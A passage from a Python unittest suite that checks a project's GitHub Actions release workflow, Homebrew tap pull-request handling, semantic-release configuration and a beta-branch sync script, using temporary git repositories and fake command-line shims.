        self.assertRegex(select, r'\[ -n "\$list" \] \|\| echo "::warning::[^"]*newer')
        for step in ("- name: " + rest).split("\n      - name: "):
            name = step.removeprefix("- name: ")
            wanted = "steps.targets.outputs.list != '' || steps.versioned.outputs.list != ''"
            if name.startswith("Close superseded Homebrew pull requests"):
                wanted = "if: steps.targets.outputs.list != ''\n"
            self.assertIn(wanted, name, step.splitlines()[0])

    def test_homebrew_pr_step_rebuilds_from_main(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Open Homebrew formula pull request", 1)[1].split("\n      - name: ", 1)[0]
        add = step.index("git add -A Formula Aliases")
        fetch = step.index('git fetch origin "+refs/heads/$branch:refs/remotes/origin/$branch"')
        reset = step.index('git reset --soft "origin/$branch"')
        self.assertLess(fetch, reset)
        self.assertLess(reset, step.index("git commit"))
        self.assertIn("git ls-remote --exit-code --heads origin", step[:reset])
        self.assertNotIn("git switch --track", step)
        self.assertNotIn("--force", step)
        self.assertNotIn("git add \"${targets[@]}\"", step)
        self.assertIn('git switch -c "$branch" origin/main', step)
        self.assertLess(step.index('git switch -c "$branch" origin/main'), add)

    def test_homebrew_job_writes_versioned_files_in_the_pr_step(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Open Homebrew formula pull request", 1)[1].split("\n      - name: ", 1)[0]
        self.assertIn("VERSIONED: ${{ steps.versioned.outputs.list }}", step)
        write = step.index('--versioned --formula "Formula/factotum@$version.rb"')
        self.assertIn('git show "origin/main:Formula/$channel"', step[:write])
        self.assertIn('git show "origin/main:$channel"', step[:write])
        self.assertLess(step.index('git switch -c "$branch" origin/main'), write)
        self.assertLess(write, step.index("git add -A Formula Aliases"))

    def test_homebrew_job_verifies_versioned_files_before_merge(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Verify and merge the Homebrew pull request", 1)[1].split("\n      - name: ", 1)[0]
        self.assertIn("VERSIONED: ${{ steps.versioned.outputs.list }}", step)
        merge = step.index("gh pr merge")
        files = step.index('files+=("Formula/factotum@$version.rb")')
        self.assertLess(files, step.index("--check-files"))
        self.assertEqual(step.count("--verify --versioned"), 1)
        verify = step.index("--verify --versioned")
        self.assertIn('--formula "Formula/factotum@$version.rb"', step[verify : verify + 120])
        exists = step.index('git cat-file -e "origin/main:Formula/factotum@')
        error = step.index("::error::", exists)
        line = step[error : step.index("\n", error)]
        self.assertIn("$url", line)
        self.assertTrue(line.endswith("exit 1"))
        self.assertLess(max(verify, exists, error), merge)

    def test_homebrew_merge_step_verifies_a_moved_formula(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Verify and merge the Homebrew pull request", 1)[1].split("\n      - name: ", 1)[0]
        self.assertIn('git show "origin/main:Formula/$target"', step)
        self.assertIn('git show "origin/main:$target"', step)
        self.assertIn('--verify --formula "Formula/$target"', step)
        self.assertNotIn('--formula "$target"', step)
        self.assertIn("Aliases/fct-beta", step)
        for path in ("factotum.rb", "factotum-beta.rb", "Formula/factotum.rb", "Formula/factotum-beta.rb"):
            self.assertIn(path, step)
        self.assertIn('--check-files "${files[@]}"', step)
        cmp = step.index("cmp -s")
        self.assertIn("moved", step[cmp - 600 : cmp + 600])
        error = step.index("::error::", cmp)
        line = step[error : step.index("\n", error)]
        self.assertIn("$url", line)
        self.assertIn("exit 1", line)
        self.assertLess(error, step.index("gh pr merge"))

    def test_homebrew_job_passes_a_rerun_the_tap_already_holds(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Open Homebrew formula pull request", 1)[1].split("\n  deployment:\n", 1)[0]
        self.assertIn("id: pr\n", step)
        self.assertIn('echo "Homebrew tap is already at v$VERSION."', step)
        self.assertIn('echo "skipped=true" >> "$GITHUB_OUTPUT"', step)
        self.assertIn('echo "branch=$branch" >> "$GITHUB_OUTPUT"', step)
        self.assertIn('echo "head=$(git rev-parse HEAD)" >> "$GITHUB_OUTPUT"', step)
        skip = step.index("git diff --quiet origin/main HEAD; then")
        self.assertNotIn("git diff --quiet origin/main HEAD --", step)
        self.assertLess(skip, step.index("gh pr create"))
        self.assertLess(step.index("Homebrew formula PR already exists"), skip)

    def test_homebrew_job_closes_superseded_tap_prs(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Close superseded Homebrew pull requests", 1)[1].split("\n  deployment:\n", 1)[0]
        self.assertIn("if: steps.targets.outputs.list != ''\n", step)
        self.assertNotIn("always()", step)
        self.assertNotIn("failure()", step)
        self.assertRegex(step, r'gh pr list --repo "\$TAP" --state open --limit \d+')
        self.assertIn("isCrossRepository", step)
        self.assertRegex(step, r"select\(\.isCrossRepository \| not\)")
        self.assertRegex(step, r'--superseded "\$VERSION" \$TARGETS')
        self.assertIn("gh pr close", step)
        self.assertIn("--delete-branch", step)
        self.assertIn('comment="Superseded by #$MERGED (factotum $VERSION)."', step)
        self.assertIn('comment="Superseded by factotum $VERSION, already in the tap."', step)
        self.assertIn('--comment "$comment"', step)
        self.assertRegex(step, r"::warning::[^\n]*\n[^\n]*(continue|done)")
        self.assertNotIn("exit 1", step)

    def test_homebrew_job_verifies_then_merges_the_tap_pr(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        step = workflow.split("- name: Verify and merge the Homebrew pull request", 1)[1].split("\n      - name: ", 1)[0]
        self.assertIn("id: merge\n", step)
        self.assertIn("if: (steps.targets.outputs.list != '' || steps.versioned.outputs.list != '') && steps.pr.outputs.skipped != 'true'", step)
        self.assertIn("GH_TOKEN: ${{ secrets.HOMEBREW_TAP_TOKEN }}", step)
        self.assertIn("working-directory: homebrew-tap", step)
        self.assertIn("mergeStateStatus", step)
        self.assertIn("headRefOid", step)
        self.assertRegex(step, r"for \w+ in \$\(seq 1 6\)")
        self.assertRegex(step, r'(?s)UNKNOWN.*sleep 5')
        unknown = step.index('[ "$state" != "UNKNOWN" ] ||')
        self.assertIn("::error::Homebrew pull request $BRANCH merge state is still UNKNOWN; leaving it open.", step)
        self.assertLess(step.index("sleep 5"), unknown)
        self.assertLess(unknown, step.index("gh pr merge"))
        check = step.index("--check-files")
        verify = step.index("--verify")
        self.assertIn('git show "origin/main:Formula/$target"', step)
        self.assertIn('--base "', step)
        merge = step.index('gh pr merge "$BRANCH" --repo "$TAP" --squash --delete-branch --match-head-commit "$HEAD_SHA"')
        self.assertLess(check, merge)
        self.assertLess(verify, merge)
        self.assertEqual(step.count("gh pr merge"), 1)
        for line in step.splitlines():
            if "::error::" in line:
                self.assertIn("pull request", line)
                self.assertRegex(line, r"\$BRANCH|\$url|\$URL")
                self.assertIn("exit 1", line)
        self.assertNotIn("gh pr close", step)
        self.assertNotIn("git push", step)
        self.assertNotIn("--auto", workflow)
        self.assertNotIn("--admin", workflow)

    def test_homebrew_job_requires_the_tap_token(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        job = workflow.split("\n  homebrew:\n", 1)[1].split("\n  deployment:\n", 1)[0]
        steps = job.split("\n    steps:\n", 1)[1]
        first_step = steps.split("\n      - ", 1)[0]
        self.assertTrue(first_step.lstrip().startswith("- name:"))
        self.assertIn("HOMEBREW_TAP_TOKEN is not set", first_step)
        self.assertIn("exit 1", first_step)
        self.assertIn("TAP_TOKEN: ${{ secrets.HOMEBREW_TAP_TOKEN }}", first_step)
        self.assertLess(steps.index("HOMEBREW_TAP_TOKEN is not set"), steps.index("actions/checkout"))
        tap_steps = job.split("repository: ${{ github.repository_owner }}/homebrew-tap", 1)[1]
        # The read-only release listing runs on the workflow token; every tap write uses the tap token.
        versioned, tap_steps = tap_steps.split("- name: Select formulas to update", 1)
        self.assertIn("GH_TOKEN: ${{ github.token }}", versioned)
        token_lines = [line.strip() for line in tap_steps.splitlines()
                       if line.strip().startswith(("token:", "GH_TOKEN:"))]
        self.assertTrue(token_lines)
        for line in token_lines:
            self.assertTrue(line.endswith("${{ secrets.HOMEBREW_TAP_TOKEN }}"), line)

    def test_homebrew_job_checks_the_asset_digest(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        job = workflow.split("\n  homebrew:\n", 1)[1].split("\n  deployment:\n", 1)[0]
        step = job.split("- name: Download release archive and calculate SHA-256", 1)[1]
        step = step.split("\n      - uses: actions/checkout", 1)[0]
        self.assertIn(".digest", step)
        self.assertIn("sha256:", step)
        error = step.index("::error::release asset")
        self.assertIn("digest", step[error:].splitlines()[0])
        self.assertTrue(step[error:].split("\n", 2)[1].strip() == "exit 1")
        self.assertLess(error, step.index('echo "sha256='))
        warning = step.index("::warning::release asset")
        self.assertIn("digest", step[warning:].splitlines()[0])
        self.assertNotIn("exit 1", step[warning:].split("\n", 2)[1])

    def test_release_workflow_uses_new_release_tag_script_and_serializes_runs(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertIn("scripts/new_release_tag.sh", workflow)
        self.assertIn("group: release-${{ github.ref }}", workflow)
        self.assertIn("cancel-in-progress: false", workflow)
        self.assertNotIn("git tag --points-at HEAD |", workflow)

    def test_release_workflow_records_each_release_in_its_environment(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertIn("\n  deployment:\n", workflow)
        job = workflow.split("\n  deployment:\n", 1)[1]
        self.assertIn("needs: release", job)
        self.assertIn("if: github.event_name == 'push' && needs.release.outputs.tag != ''", job)
        self.assertIn("name: ${{ github.ref_name == 'beta' && 'beta' || 'stable' }}", job)
        self.assertIn(
            "url: ${{ github.server_url }}/${{ github.repository }}/releases/tag/${{ needs.release.outputs.tag }}",
            job,
        )
        self.assertNotIn("permissions:", job)
        self.assertNotIn("secrets.", job)

    def test_only_the_deployment_job_declares_an_environment(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertEqual(workflow.count("environment:"), 1)
        self.assertGreater(workflow.index("environment:"), workflow.index("\n  deployment:\n"))
        sync = (ROOT / ".github" / "workflows" / "sync-beta.yml").read_text()
        self.assertNotIn("environment:", sync)

    def _new_release_tag(self, setup):
        script = ROOT / "scripts" / "new_release_tag.sh"
        with tempfile.TemporaryDirectory() as tmp:
            repo = Path(tmp) / "repo"
            repo.mkdir()
            env = {"PATH": os.environ["PATH"], "HOME": tmp, "GIT_CONFIG_GLOBAL": os.devnull,
                   "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
                   "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}

            def git(*args):
                subprocess.run(["git", *args], cwd=repo, env=env, check=True, capture_output=True)

            git("init", "-q")
            git("commit", "-q", "--allow-empty", "-m", "one")
            git("tag", "v0.0.0")
            before = Path(tmp) / "before.txt"
            before.write_text(subprocess.run(["git", "tag", "--list"], cwd=repo, env=env, check=True,
                                             capture_output=True, text=True).stdout)
            setup(git)
            result = subprocess.run(["bash", str(script), str(before)], cwd=repo, env=env,
                                    capture_output=True, text=True)
            self.assertEqual(result.returncode, 0, result.stderr)
            return result.stdout.strip()

    def test_new_release_tag_is_empty_without_a_new_tag(self):
        self.assertEqual(self._new_release_tag(lambda git: None), "")

    def test_new_release_tag_reports_a_new_tag_on_head(self):
        def setup(git):
            git("commit", "-q", "--allow-empty", "-m", "two")
            git("tag", "v0.1.0")
        self.assertEqual(self._new_release_tag(setup), "v0.1.0")

    def test_new_release_tag_ignores_an_old_tag_on_head(self):
        def setup(git):
            git("commit", "-q", "--allow-empty", "-m", "two")
        self.assertEqual(self._new_release_tag(setup), "")

    def test_new_release_tag_ignores_a_non_semver_tag(self):
        def setup(git):
            git("tag", "nightly")
        self.assertEqual(self._new_release_tag(setup), "")

    def test_new_release_tag_ignores_a_new_tag_not_on_head(self):
        def setup(git):
            git("tag", "v0.2.0")
            git("commit", "-q", "--allow-empty", "-m", "two")
        self.assertEqual(self._new_release_tag(setup), "")

    def test_new_release_tag_picks_the_highest_version(self):
        def setup(git):
            git("tag", "v0.9.1")
            git("tag", "v0.10.0")
        self.assertEqual(self._new_release_tag(setup), "v0.10.0")

    def test_new_release_tag_reports_a_new_beta_tag_on_head(self):
        def setup(git):
            git("tag", "v0.2.0-beta.1")
        self.assertEqual(self._new_release_tag(setup), "v0.2.0-beta.1")

    def test_new_release_tag_picks_the_highest_beta_number(self):
        def setup(git):
            git("tag", "v0.2.0-beta.9")
            git("tag", "v0.2.0-beta.10")
        self.assertEqual(self._new_release_tag(setup), "v0.2.0-beta.10")

    def _plugin_names(self, config):
        return [p if isinstance(p, str) else p[0] for p in config["plugins"]]

    def test_release_config_for_main_is_the_committed_config(self):
        committed = json.loads((ROOT / ".releaserc.json").read_text())
        self.assertEqual(release_config.build_config("main"), committed)

    def test_release_config_for_beta_drops_changelog_and_git_plugins(self):
        committed = json.loads((ROOT / ".releaserc.json").read_text())
        beta = release_config.build_config("beta")
        self.assertEqual(
            self._plugin_names(beta),
            [
                "@semantic-release/commit-analyzer",
                "@semantic-release/release-notes-generator",
                "@semantic-release/exec",
                "@semantic-release/github",
            ],
        )
        by_name = {p[0]: p for p in committed["plugins"] if not isinstance(p, str)}
        self.assertIn(by_name["@semantic-release/exec"], beta["plugins"])
        self.assertIn(by_name["@semantic-release/github"], beta["plugins"])
        self.assertEqual(beta["branches"], committed["branches"])
        self.assertEqual(beta["tagFormat"], committed["tagFormat"])
        # the committed config is not mutated
        self.assertIn("@semantic-release/git", self._plugin_names(committed))

    def test_release_config_refuses_an_unknown_branch(self):
        with self.assertRaisesRegex(ValueError, "next"):
            release_config.build_config("next")

    def test_release_config_cli_writes_two_space_indented_json(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "rc.json"
            subprocess.run(
                [sys.executable, str(ROOT / "scripts" / "release_config.py"), "--branch", "beta", "--output", str(out)],
                check=True, capture_output=True, text=True,
            )
            text = out.read_text()
            self.assertEqual(json.loads(text), release_config.build_config("beta"))
            self.assertEqual(text, json.dumps(release_config.build_config("beta"), indent=2) + "\n")

    def test_release_config_cli_unknown_branch_fails_and_writes_nothing(self):
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "rc.json"
            result = subprocess.run(
                [sys.executable, str(ROOT / "scripts" / "release_config.py"), "--branch", "next", "--output", str(out)],
                capture_output=True, text=True,
            )
            self.assertNotEqual(result.returncode, 0)
            self.assertIn("next", result.stderr)
            self.assertFalse(out.exists())

    def test_new_release_tag_ignores_a_non_beta_prerelease_tag(self):
        def setup(git):
            git("tag", "v0.2.0-rc.1")
        self.assertEqual(self._new_release_tag(setup), "")

    def test_release_workflow_tests_then_runs_pinned_semantic_release(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        self.assertIn("push:\n    branches:\n      - main\n      - beta\n", workflow)
        self.assertIn("python3 -m unittest discover -s tests -p 'test_*.py'", workflow)
        self.assertIn("needs: test", workflow)
        self.assertIn("npx --yes", workflow)
        for pin in ("semantic-release@24.2.9", "@semantic-release/changelog@6.0.3",
                    "@semantic-release/exec@6.0.3", "@semantic-release/git@10.0.1"):
            self.assertIn(pin, workflow)

    def test_release_workflow_derives_beta_config_before_semantic_release(self):
        workflow = (ROOT / ".github" / "workflows" / "release.yml").read_text()
        release_job = workflow.split("\n  release:\n", 1)[1].split("\n  homebrew:\n", 1)[0]
        step = "python3 scripts/release_config.py --branch beta --output .releaserc.json"
        self.assertEqual(release_job.count(step), 1)
        self.assertLess(release_job.index(step), release_job.index("Run semantic-release"))
        before = release_job[:release_job.index(step)]
        guard = before[before.rindex("      - name:"):]
        self.assertIn("if: github.ref == 'refs/heads/beta'", guard)

    def test_sync_beta_workflow_runs_after_main_release_runs_only(self):
        path = ROOT / ".github" / "workflows" / "sync-beta.yml"
        self.assertTrue(path.exists())
        workflow = path.read_text()
        self.assertIn("name: Sync beta", workflow)
        self.assertIn("  workflow_run:\n    workflows: [Release]\n    types: [completed]\n"
                      "    branches: [main]\n", workflow)
        self.assertIn("  workflow_dispatch:\n", workflow)
        self.assertIn("if: github.event_name == 'workflow_dispatch' || "
                      "(github.event.workflow_run.conclusion != 'cancelled' && "
                      "github.event.workflow_run.event == 'push')", workflow)
        self.assertNotIn("conclusion == 'success'", workflow)
        self.assertIn("concurrency:\n  group: sync-beta\n  cancel-in-progress: false\n", workflow)
        self.assertIn("permissions:\n  contents: read\n", workflow)
        self.assertIn("    permissions:\n      contents: write\n      pull-requests: write\n", workflow)
        self.assertIn("fetch-depth: 0", workflow)
        token = "${{ secrets.RELEASE_TOKEN || secrets.GITHUB_TOKEN }}"
        self.assertIn("token: " + token, workflow)
        self.assertIn("GH_TOKEN: " + token, workflow)
        self.assertIn("SYNC_AUTO_MERGE: ${{ secrets.RELEASE_TOKEN != '' }}", workflow)
        self.assertIn('git config user.name "github-actions[bot]"', workflow)
        self.assertIn('git config user.email "41898282+github-actions[bot]@users.noreply.github.com"',
                      workflow)
        self.assertIn("run: bash scripts/sync_beta.sh origin", workflow)
        self.assertNotIn("antch57", workflow)

    def _sync_beta(self, setup, open_pr="", reject_beta=False, pr_json=None, auto_merge=False, merge_fails=False,
                    merge_tree_status=None):
        """Run sync_beta.sh in a clone of a temp bare origin; setup(git, work) shapes main and beta."""
        script = ROOT / "scripts" / "sync_beta.sh"
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            env = {"PATH": os.environ["PATH"], "HOME": str(tmp), "GIT_CONFIG_GLOBAL": os.devnull,
                   "GIT_AUTHOR_NAME": "t", "GIT_AUTHOR_EMAIL": "t@t",
                   "GIT_COMMITTER_NAME": "t", "GIT_COMMITTER_EMAIL": "t@t"}
            if auto_merge:
                env["SYNC_AUTO_MERGE"] = "true"
            origin = tmp / "origin.git"
            work = tmp / "work"

            def run(*args, cwd):
                return subprocess.run(args, cwd=cwd, env=env, check=True, capture_output=True, text=True).stdout.strip()

            run("git", "init", "-q", "--bare", "-b", "main", str(origin), cwd=tmp)
            run("git", "clone", "-q", str(origin), str(work), cwd=tmp)
            run("git", "checkout", "-q", "-b", "main", cwd=work)
            run("git", "commit", "-q", "--allow-empty", "-m", "base", cwd=work)
            run("git", "push", "-q", "origin", "main", cwd=work)

            def git(*args):
                return run("git", *args, cwd=work)

            def commit(name, files=None):
                for rel, text in (files or {}).items():
                    (work / rel).write_text(text)
                    git("add", rel)
                git("commit", "-q", "--allow-empty", "-m", name)

            setup(git, commit)
            git("push", "-q", "origin", "main")
            if reject_beta:
                hook = origin / "hooks" / "pre-receive"
                hook.write_text("#!/bin/sh\nwhile read old new ref; do\n"
                                "  [ \"$ref\" = refs/heads/beta ] && { echo 'beta is locked' >&2; exit 1; }\n"
                                "done\nexit 0\n")
                hook.chmod(0o755)
            clone = tmp / "clone"
            run("git", "clone", "-q", str(origin), str(clone), cwd=tmp)
            bin_dir = tmp / "bin"
            bin_dir.mkdir()
            calls = tmp / "gh-calls.txt"
            listing = tmp / "gh-list.txt"
            listing.write_text(open_pr)
            gh = bin_dir / "gh"
            json_file = tmp / "gh-json.txt"
            if pr_json is not None:
                json_file.write_text(pr_json)
            # With pr_json set, the fake applies the --jq filter to it, as the real gh would.
            gh.write_text('#!/bin/sh\necho "$*" >> "%s"\n'
                          'if [ "$1 $2" = "pr list" ]; then\n'
                          '  if [ -s "%s" ]; then\n'
                          '    q=""; while [ $# -gt 0 ]; do [ "$1" = "--jq" ] && q="$2"; shift; done\n'
                          '    jq -r "$q" "%s"\n'
                          '  else cat "%s"; fi\nfi\n'
                          'if [ "$1 $2" = "pr create" ]; then echo https://github.com/acme/widget/pull/7; fi\n'
                          'if [ "$1 $2" = "pr merge" ] && [ "%s" = "1" ]; then exit 1; fi\n'
                          'exit 0\n' % (calls, json_file, json_file, listing, "1" if merge_fails else "0"))
            gh.chmod(0o755)
            if merge_tree_status is not None:
                # a git shim that makes merge-tree exit with the given status and defers everything else
                real_git = shutil.which("git")
                shim = bin_dir / "git"
                shim.write_text('#!/bin/sh\n[ "$1" = "merge-tree" ] && exit %d\nexec "%s" "$@"\n'
                                % (merge_tree_status, real_git))
                shim.chmod(0o755)
            env["PATH"] = f"{bin_dir}{os.pathsep}{env['PATH']}"
            before = run("git", "rev-parse", "refs/heads/beta", cwd=origin) if self._has_ref(origin, env) else ""
            result = subprocess.run(["bash", str(script), "origin"], cwd=clone, env=env,
                                    capture_output=True, text=True)
            after = run("git", "rev-parse", "refs/heads/beta", cwd=origin) if self._has_ref(origin, env) else ""
            main = run("git", "rev-parse", "refs/heads/main", cwd=origin)
            gh_calls = calls.read_text().splitlines() if calls.exists() else []
            return result, before, after, main, gh_calls

    def _has_ref(self, origin, env):
        return subprocess.run(["git", "rev-parse", "-q", "--verify", "refs/heads/beta"], cwd=origin, env=env,
                              capture_output=True).returncode == 0

    def _beta_behind(self, git, commit):
        git("branch", "beta")
        commit("next")

    def test_sync_beta_fast_forwards_a_beta_that_is_behind(self):
        result, before, after, main, calls = self._sync_beta(
            lambda git, commit: (git("push", "-q", "origin", "main:beta"), commit("next")))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotEqual(before, main)
        self.assertEqual(after, main)
        self.assertEqual(calls, [])

    def test_sync_beta_leaves_an_equal_beta_alone(self):
        result, before, after, main, calls = self._sync_beta(
            lambda git, commit: git("push", "-q", "origin", "main:beta"))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("in sync", result.stdout)
        self.assertEqual(before, after)
        self.assertEqual(calls, [])

    def test_sync_beta_leaves_a_beta_that_is_ahead_alone(self):
        def setup(git, commit):
            git("checkout", "-q", "-b", "beta")
            commit("beta work")
            git("push", "-q", "origin", "beta")
            git("checkout", "-q", "main")

        result, before, after, main, calls = self._sync_beta(setup)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertNotEqual(after, main)
        self.assertEqual(before, after)
        self.assertEqual(calls, [])

    def test_sync_beta_accepts_a_missing_beta_branch(self):
        result, before, after, main, calls = self._sync_beta(lambda git, commit: commit("next"))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("beta", result.stdout)
        self.assertEqual(after, "")
        self.assertEqual(calls, [])

    def _diverge(self, git, commit):
        git("checkout", "-q", "-b", "beta")
        commit("beta work")
        git("push", "-q", "origin", "beta")
        git("checkout", "-q", "main")
        commit("hotfix")

    def test_sync_beta_opens_a_pull_request_for_a_diverged_beta(self):
        result, before, after, main, calls = self._sync_beta(self._diverge)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(before, after)
        creates = [c for c in calls if c.startswith("pr create")]
        self.assertEqual(len(creates), 1, calls)
        self.assertIn("--base beta", creates[0])
        self.assertIn("--head main", creates[0])
        self.assertIn("chore(beta): sync main into beta", creates[0])
        self.assertIn("::warning::", result.stdout)
        self.assertIn("merge commit", result.stdout)

    def test_sync_beta_fails_on_a_conflicting_divergence(self):
        def setup(git, commit):
            commit("add file", {"f.txt": "one\n"})
            git("checkout", "-q", "-b", "beta")
            commit("beta edit", {"f.txt": "beta\n"})
            git("push", "-q", "origin", "beta")
            git("checkout", "-q", "main")
            commit("main edit", {"f.txt": "main\n"})

        result, before, after, main, calls = self._sync_beta(setup, auto_merge=True)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("::error::", result.stdout)
        self.assertIn("conflict", result.stdout)
        self.assertNotIn("Merge it with a merge commit", result.stdout)
        self.assertEqual(before, after)
        self.assertEqual(len([c for c in calls if c.startswith("pr create")]), 1, calls)
        self.assertEqual([c for c in calls if c.startswith("pr merge")], [])

    def test_sync_beta_reports_a_merge_tree_failure_as_an_error_not_a_conflict(self):
        result, before, after, main, calls = self._sync_beta(self._diverge, auto_merge=True, merge_tree_status=2)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("::error::", result.stdout + result.stderr)
        self.assertIn("could not check", result.stdout + result.stderr)
        self.assertNotIn("conflicts with beta", result.stdout + result.stderr)
        self.assertEqual([c for c in calls if c.startswith("pr create")], [])
        self.assertEqual([c for c in calls if c.startswith("pr merge")], [])

    def test_sync_beta_reuses_an_open_pull_request(self):
        result, before, after, main, calls = self._sync_beta(self._diverge, open_pr="42\n")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(before, after)
        self.assertEqual([c for c in calls if c.startswith("pr create")], [])
        self.assertTrue([c for c in calls if c.startswith("pr list")])

    def test_sync_beta_ignores_pull_requests_from_forks(self):
        fork = '[{"number": 7, "isCrossRepository": true}]'
        result, before, after, main, calls = self._sync_beta(self._diverge, pr_json=fork)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(len([c for c in calls if c.startswith("pr create")]), 1, calls)
        self.assertIn("isCrossRepository", [c for c in calls if c.startswith("pr list")][0])
        mixed = '[{"number": 7, "isCrossRepository": true}, {"number": 9, "isCrossRepository": false}]'
        result, before, after, main, calls = self._sync_beta(self._diverge, pr_json=mixed)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual([c for c in calls if c.startswith("pr create")], [])
        self.assertIn("#9", result.stdout)

    def test_sync_beta_fails_when_the_push_is_rejected(self):
        result, before, after, main, calls = self._sync_beta(
            lambda git, commit: (git("push", "-q", "origin", "main:beta"), commit("next")), reject_beta=True)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("beta", result.stdout + result.stderr)
        self.assertEqual(before, after)
        self.assertNotEqual(after, main)
        self.assertEqual(calls, [])

    def test_sync_beta_arms_auto_merge_on_a_new_pull_request(self):
        result, before, after, main, calls = self._sync_beta(self._diverge, auto_merge=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(before, after)
        self.assertEqual([c for c in calls if c.startswith("pr merge")], ["pr merge 7 --auto --merge"])

    def test_sync_beta_rearms_auto_merge_on_a_reused_pull_request(self):
        result, before, after, main, calls = self._sync_beta(self._diverge, open_pr="42\n", auto_merge=True)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual([c for c in calls if c.startswith("pr create")], [])
        self.assertEqual([c for c in calls if c.startswith("pr merge")], ["pr merge 42 --auto --merge"])

    def test_sync_beta_leaves_the_pull_request_for_a_person_without_auto_merge(self):
        result, before, after, main, calls = self._sync_beta(self._diverge)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual([c for c in calls if c.startswith("pr merge")], [])
        self.assertIn("::warning::", result.stdout)
        self.assertIn("merge commit", result.stdout)

    def test_sync_beta_fails_when_auto_merge_is_refused(self):
        result, before, after, main, calls = self._sync_beta(self._diverge, auto_merge=True, merge_fails=True)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("::error::", result.stdout)
        self.assertIn("#7", result.stdout)
        # it states what happened and lists causes, rather than blaming one setting
        self.assertIn("could not arm auto-merge", result.stdout)
        self.assertIn("likely causes", result.stdout)
        self.assertIn("allow auto-merge", result.stdout)
        self.assertNotIn("check that allow auto-merge is on", result.stdout)

    def test_sync_beta_script_never_forces_or_merges(self):
        text = (ROOT / "scripts" / "sync_beta.sh").read_text()
        self.assertTrue(text.startswith("#!/usr/bin/env bash\n"))
        self.assertIn("set -euo pipefail", text)
        self.assertNotRegex(text, r"--force|--force-with-lease|push\s+(-\w*f|\S*\s+\+)|git merge(\s|$)|--squash|--rebase|--admin")
        for line in text.splitlines():
            if "gh pr merge" in line:
                self.assertIn("--auto --merge", line)
        self.assertTrue(os.access(ROOT / "scripts" / "sync_beta.sh", os.X_OK))

    def test_sync_beta_script_is_syntax_checked_in_ci(self):
        for name in ("ci.yml", "release.yml"):
            text = (ROOT / ".github" / "workflows" / name).read_text()
            self.assertIn("scripts/sync_beta.sh", text, name)

    def test_old_release_flow_is_gone(self):
        for name in (".github/workflows/semantic-version.yml", ".github/workflows/tag-release.yml",
                     "scripts/release_branch.sh"):
            self.assertFalse((ROOT / name).exists(), name)
        for name in ("ci.yml", "release.yml"):
            text = (ROOT / ".github" / "workflows" / name).read_text()
            self.assertNotIn("release_branch", text)
        ci = (ROOT / ".github" / "workflows" / "ci.yml").read_text()
        self.assertIn("bash -n install.sh uninstall.sh bin/factotum hooks/factotum-hook.sh "
                      "scripts/new_release_tag.sh scripts/sync_beta.sh scripts/branch-protection.sh scripts/dev/sandbox\n", ci)
        self.assertNotIn("--dry-run", ci)

    def test_semantic_release_configuration_is_complete(self):
        config = json.loads((ROOT / ".releaserc.json").read_text())
        self.assertEqual(config["branches"], ["main", {"name": "beta", "prerelease": True}])
        self.assertEqual(config["tagFormat"], "v${version}")
        plugins = {p[0] if isinstance(p, list) else p: p[1] if isinstance(p, list) else {}
                   for p in config["plugins"]}
        self.assertEqual(set(plugins), {
            "@semantic-release/commit-analyzer", "@semantic-release/release-notes-generator",
            "@semantic-release/changelog", "@semantic-release/exec",
            "@semantic-release/git", "@semantic-release/github"})
        prepare = plugins["@semantic-release/exec"]["prepareCmd"]
        self.assertIn("python3 scripts/release_version.py --set ${nextRelease.version}", prepare)
        self.assertIn("python3 scripts/package.py", prepare)
        self.assertEqual(sorted(plugins["@semantic-release/git"]["assets"]), sorted(
            ["VERSION", ".claude-plugin/plugin.json", ".claude-plugin/marketplace.json", "CHANGELOG.md"]))
        self.assertEqual(plugins["@semantic-release/git"]["message"],
                         "chore(release): ${nextRelease.version} [skip ci]")

    def test_release_version_script_only_sets_a_version(self):
        text = (ROOT / "scripts" / "release_version.py").read_text()
        self.assertIn("--set", text)
        self.assertNotIn("--apply", text)
        self.assertNotIn("bump_for_commits", text)


    def _branch_protection(self, rulesets, args=("acme/widget",), fail_list=False):
        """Run branch-protection.sh with a fake gh; `rulesets` is the JSON list gh returns for existing rulesets."""
        script = ROOT / "scripts" / "branch-protection.sh"
        with tempfile.TemporaryDirectory() as tmp:
            tmp = Path(tmp)
            bin_dir = tmp / "bin"
